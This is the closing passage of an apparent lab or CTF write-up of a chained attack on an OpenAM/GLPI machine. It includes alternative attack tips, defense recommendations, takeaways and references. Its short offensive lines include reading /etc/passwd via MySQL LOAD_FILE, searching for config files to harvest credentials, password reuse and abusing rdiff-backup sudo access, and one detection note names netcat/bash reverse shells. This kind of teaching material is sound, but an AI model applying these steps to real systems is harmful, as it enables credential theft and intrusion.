- Look for MySQL file read/write privileges (`SELECT LOAD_FILE('/etc/passwd')`)
- Check for phpMyAdmin or Adminer web interfaces

### Decryption Phase
- If the crypto key wasn't found, try brute-forcing common key derivation schemes
- Check if GLPI uses a known default key in certain versions
- Look for the key in environment variables, Docker configs, or other config files
- Try older/weaker encryption methods that GLPI may have used in previous versions

### Privilege Escalation Phase
- Kernel exploits for the specific Ubuntu/kernel version
- Check for Docker or LXC container escape if applicable
- Look for password reuse (try owen's password for root)
- Check for misconfigured file permissions on system files

---

## Defense Recommendations

### 1. Patch Management
- **Keep OpenAM/ForgeRock updated** to the latest security patches. Subscribe to ForgeRock security advisories
- Implement a vulnerability management program that tracks CVEs for all deployed software
- Use automated scanning tools (Nessus, Qualys, OpenVAS) for regular vulnerability assessments

### 2. Network Segmentation
- **Do not expose GLPI (port 3000) externally.** IT management applications should only be accessible from management networks
- Place OpenAM and GLPI on separate network segments with firewall rules
- Use a reverse proxy (nginx/Apache) with proper access controls for both applications

### 3. Key Management
- **Never store encryption keys on the same server as the encrypted data**
- Use a dedicated key management solution: AWS KMS, HashiCorp Vault, Azure Key Vault, or an HSM
- Implement key rotation policies (rotate keys at least annually)
- Use different encryption keys for different data classifications

### 4. Database Security
- Use separate database users with minimal required privileges for each application
- Encrypt database connections with TLS/SSL
- Implement database activity monitoring and alerting
- Regularly audit database access patterns

### 5. LDAP Security
- Use managed service accounts with minimal LDAP permissions for bind operations
- Implement LDAP over TLS (LDAPS) for all connections
- Audit LDAP bind account permissions — they should only have read access to the specific OUs needed
- Monitor for unusual LDAP queries that could indicate compromise

### 6. Sudo Configuration
- **Never give sudo access to backup tools without strict restrictions**
- If rdiff-backup sudo access is needed, use `--restrict-path` with a specific, narrow directory
- Consider using dedicated backup solutions with their own security model (Bacula, Amanda, Veeam)
- Audit sudo configurations regularly: `sudo -l` for all users
- Use `sudoers` NOPASSWD sparingly and only for specific, necessary commands

### 7. Monitoring and Detection
- Monitor for reverse shell indicators: unusual outbound connections, netcat/bash processes, etc.
- Alert on `sudo` usage of backup tools outside normal backup windows
- Monitor MySQL queries for unusual patterns (reading authldap tables, etc.)
- Implement file integrity monitoring (AIDE, OSSEC, Tripwire) for sensitive config files

---

## Key Takeaways

### 1. Chained Exploitation
This machine demonstrates a **realistic 5-step exploitation chain** where no single vulnerability provides full access. Each step depends on careful enumeration and leveraging the findings of the previous step. This mirrors real-world penetration tests where attackers chain multiple low/medium-severity findings into critical impact.

### 2. Configuration Files Are Gold
`find / -name "config_db.php" 2>/dev/null` is a go-to command after getting any shell. Web application configuration files are the **single most reliable source** of credentials during post-exploitation. Always search for `*.conf`, `*.config`, `*.cfg`, `*.ini`, `*.env`, `*.properties`, and application-specific config files.

### 3. Encrypted ≠ Secure (Without Proper Key Management)
XChaCha20-Poly1305 is a modern, secure cipher — but it was completely defeated because the encryption key was stored on the same filesystem. **Encryption without proper key management is security theater.** This is a common finding in real-world assessments and a frequent exam topic.

### 4. LDAP Bind Passwords Are High-Value Targets
Applications that authenticate against LDAP must store the bind password in a retrievable format (encrypted, not hashed). This makes LDAP bind credentials a prime target — if you can decrypt them, you often gain access to domain accounts.

### 5. Backup Tools = File System Access
Any backup utility that runs as root (via sudo or cron) effectively has **unlimited read/write access** to the filesystem. `rdiff-backup`, `rsync`, `tar`, `zip`, `cp`, and similar tools are all documented on GTFOBins as privilege escalation vectors. Always check `sudo -l` immediately after gaining user access.

### 6. OSCP Exam Relevance
This machine's complexity level (web exploit → config file → database → crypto → privesc) is representative of **OSCP+ level machines**. Key skills demonstrated:
- Web application enumeration and CVE exploitation
- Post-exploitation enumeration methodology
- Database credential discovery and enumeration
- Understanding of encryption vs hashing
- Sudo-based privilege escalation
- The importance of systematic, step-by-step exploitation

### 7. Real-World Parallels
The attack chain demonstrated here closely mirrors **actual enterprise breaches**:
- **SolarWinds (2020):** Compromised build system → credential theft → lateral movement
- **Colonial Pipeline (2021):** VPN credential compromise → lateral movement → ransomware
- **Healthcare breaches:** Often start with web application exploits → database access → patient data
- The pattern of "compromise one system → find credentials → move laterally" is the **most common attack pattern** in enterprise networks

---

## References

- **OpenAM/ForgeRock Security Advisories:** https://backstage.forgerock.com/knowledge/kb/book/b21824339
- **GLPI Security Advisories:** https://github.com/glpi-project/glpi/security/advisories
- **XChaCha20-Poly1305 (libsodium documentation):** https://doc.libsodium.org/secret-key_cryptography/aead/chacha20-poly1305/xchacha20-poly1305_construction
- **GTFOBins — rdiff-backup:** https://gtfobins.github.io/gtfobins/rdiff-backup/
- **OWASP Testing Guide — Configuration Management:** https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/
- **PHP sodium extension documentation:** https://www.php.net/manual/en/book.sodium.php
- **PyNaCl (Python bindings for libsodium):** https://pynacl.readthedocs.io/
- **LDAP Security Best Practices:** https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html
- **Sudo Security Policy:** https://www.sudo.ws/docs/man/sudoers.man/
- **LinPEAS — Linux Privilege Escalation Awesome Script:** https://github.com/peass-ng/PEASS-ng
